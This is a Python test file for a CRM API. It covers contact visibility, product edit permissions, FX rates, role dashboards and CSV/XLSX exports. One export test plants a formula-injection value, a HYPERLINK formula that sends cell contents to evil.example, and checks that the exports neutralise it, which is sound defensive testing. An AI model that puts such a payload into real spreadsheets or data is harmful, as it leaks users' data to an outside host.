"""§20 screens 6/7/9/11/12 and §21 dashboards (11 Nov plan WP28) over HTTP."""

from __future__ import annotations

import io
from typing import Any

import httpx
import pytest
from conftest import MD_ID, MGR_ID, PRODUCT_ID, SALES2_ID, SALES_ID, Seed, assign, new_phone
from openpyxl import load_workbook  # type: ignore[import-untyped]
from test_api_db import Auth
from test_api_db import api as api  # noqa: PLC0414 - re-export the `api` fixture

from kx.core.auth import Role
from kx.core.contracts import AiRole, ContactPatch
from kx.crm.gateway import CrmGatewayImpl

pytestmark = [pytest.mark.db, pytest.mark.usefixtures("cost_mode")]
Api = tuple[httpx.AsyncClient, Auth]


async def test_contacts_follow_deal_visibility(api: Api, databases: Any, deps: Any, seed: Seed) -> None:
    client, auth = api
    gw = CrmGatewayImpl(databases, deps)
    deal_id = await gw.resolve_deal("whatsapp", new_phone(), None)
    await gw.set_contact(deal_id, ContactPatch(name="Visible Omar"), AiRole.CONTACT_CAPTURE)
    await assign(databases, deal_id, SALES_ID)
    auth.as_(Role.SALES, SALES_ID)
    mine = (await client.get("/v1/contacts", params={"q": "Visible Omar"})).json()["items"]
    assert [c["full_name"] for c in mine] == ["Visible Omar"]
    auth.as_(Role.SALES, SALES2_ID)
    assert (await client.get("/v1/contacts", params={"q": "Visible Omar"})).json()["items"] == []
    r = await client.get(f"/v1/contacts/{mine[0]['id']}")
    assert r.status_code == 404
    auth.as_(Role.SALES, SALES_ID)
    r = await client.patch(f"/v1/contacts/{mine[0]['id']}", json={"designation": "Buyer"})
    assert r.status_code == 200 and r.json()["designation"] == "Buyer"


async def test_product_edits_touch_only_crm_owned_fields(api: Api, seed: Seed) -> None:
    client, auth = api
    auth.as_(Role.MANAGER, MGR_ID)
    name = (await client.get(f"/v1/products/{PRODUCT_ID}")).json()["name"]
    r = await client.patch(f"/v1/products/{PRODUCT_ID}", json={"moq": 20_000, "name": "ignored"})
    assert r.status_code == 200 and r.json()["moq"] == 20_000
    assert r.json()["name"] == name  # D22: the CMS owns the description
    auth.as_(Role.MANAGER, MGR_ID, mfa=False)
    assert (await client.patch(f"/v1/products/{PRODUCT_ID}", json={"moq": 1})).status_code == 403


async def test_fx_override_wins(api: Api, seed: Seed) -> None:
    client, auth = api
    auth.as_(Role.MANAGER, MGR_ID)
    r = await client.post(
        "/v1/fx-rates", json={"currency": "USD", "rate_to_aed": "3.68", "as_of": "2025-11-12"}
    )
    assert r.status_code == 201 and r.json()["source"] == "manual"
    rates = {x["currency"]: x for x in (await client.get("/v1/fx-rates")).json()}
    assert set(rates) <= {"AED", "USD"}  # 27 Dec: the only currencies a quotation is written in
    refused = {"currency": "SAR", "rate_to_aed": "0.98", "as_of": "2025-11-12"}
    assert (await client.post("/v1/fx-rates", json=refused)).status_code == 422


async def test_dashboards_per_role(api: Api, seed: Seed) -> None:
    client, auth = api
    auth.as_(Role.SALES, SALES_ID)
    mine = await client.get("/v1/dashboards/salesperson")
    assert mine.status_code == 200 and mine.json()["name"] == "Sara"
    assert (
        await client.get("/v1/dashboards/salesperson", params={"user_id": str(SALES2_ID)})
    ).status_code == 403
    assert (await client.get("/v1/dashboards/manager")).status_code == 403
    auth.as_(Role.MANAGER, MGR_ID)
    board = (await client.get("/v1/dashboards/manager")).json()
    assert {"salespeople", "opted_out", "opt_out_reasons", "sla_breaches"} <= board.keys()
    assert (await client.get("/v1/dashboards/md")).status_code == 403
    auth.as_(Role.MD, MD_ID)
    md = (await client.get("/v1/dashboards/md")).json()
    assert {"pipeline_aed_by_stage", "win_rate", "takeover_queue", "top_buyers"} <= md.keys()


async def test_exports_csv_and_xlsx(api: Api, seed: Seed) -> None:
    client, auth = api
    auth.as_(Role.MANAGER, MGR_ID)
    csv = await client.get("/v1/exports/products", params={"format": "csv"})
    assert csv.status_code == 200 and csv.text.splitlines()[0].startswith("sku,name,category_code")
    xlsx = await client.get("/v1/exports/products", params={"format": "xlsx"})
    sheet = load_workbook(io.BytesIO(xlsx.content)).active
    assert sheet is not None and sheet.cell(1, 1).value == "sku"


async def test_exports_neutralise_formula_cells(api: Api, databases: Any, deps: Any, seed: Seed) -> None:
    """M4: a buyer-chosen name that a spreadsheet would run as a formula is exported as plain text."""
    client, auth = api
    hostile = '=HYPERLINK("https://evil.example/?"&A2,"click")'
    gw = CrmGatewayImpl(databases, deps)
    deal_id = await gw.resolve_deal("whatsapp", new_phone(), None)
    await gw.set_contact(deal_id, ContactPatch(name=hostile), AiRole.CONTACT_CAPTURE)
    auth.as_(Role.MANAGER, MGR_ID)
    csv = (await client.get("/v1/exports/contacts", params={"format": "csv"})).text
    assert "'=HYPERLINK(" in csv and ',"=HYPERLINK(' not in csv and "\n=HYPERLINK(" not in csv
    xlsx = await client.get("/v1/exports/contacts", params={"format": "xlsx"})
    sheet = load_workbook(io.BytesIO(xlsx.content)).active
    assert sheet is not None
    cells = [c for row in sheet.iter_rows(min_row=2) for c in row if c.value == hostile]
    assert cells and all(c.data_type == "s" for c in cells)  # a string, never a formula ("f")


async def test_waiting_for_me_counts_what_the_inbox_shows(
    api: Api, seed: Seed, databases: Any, deps: Any
) -> None:
    """CRM-04 (2 Dec e2e, WP-E5): the home screen said 3 waiting while the inbox was empty. "Waiting for me"
    counts the tasks and approvals the inbox shows the salesperson, assigned to them; a task kind the inbox does
    not show (phone_unreached) is not counted."""
    from kx.core.settings import LogicalDb
    from kx.crm import models as m

    gw = CrmGatewayImpl(databases, deps)
    deal_id = await gw.resolve_deal("whatsapp", new_phone(), None)
    await assign(databases, deal_id, SALES_ID)
    async with databases.transaction(LogicalDb.CRM) as s:
        s.add(m.Task(deal_id=deal_id, kind="pricing_needed", assigned_user_id=SALES_ID, payload={}))
        s.add(m.Task(deal_id=deal_id, kind="phone_unreached", assigned_user_id=SALES_ID, payload={}))
    client, auth = api
    auth.as_(Role.SALES, SALES_ID)
    inbox = (await client.get("/v1/inbox")).json()
    board = (await client.get("/v1/dashboards/salesperson")).json()
    # not counted: messages, and a price only the manager answers (28 Dec: the salesperson follows it)
    to_act = [i for i in inbox if i["kind"] not in ("buyer_message", "unverified_email", "price_request")]
    assert board["waiting_for_me"] == len(to_act)
    assert "pricing_needed" in [i["kind"] for i in inbox]
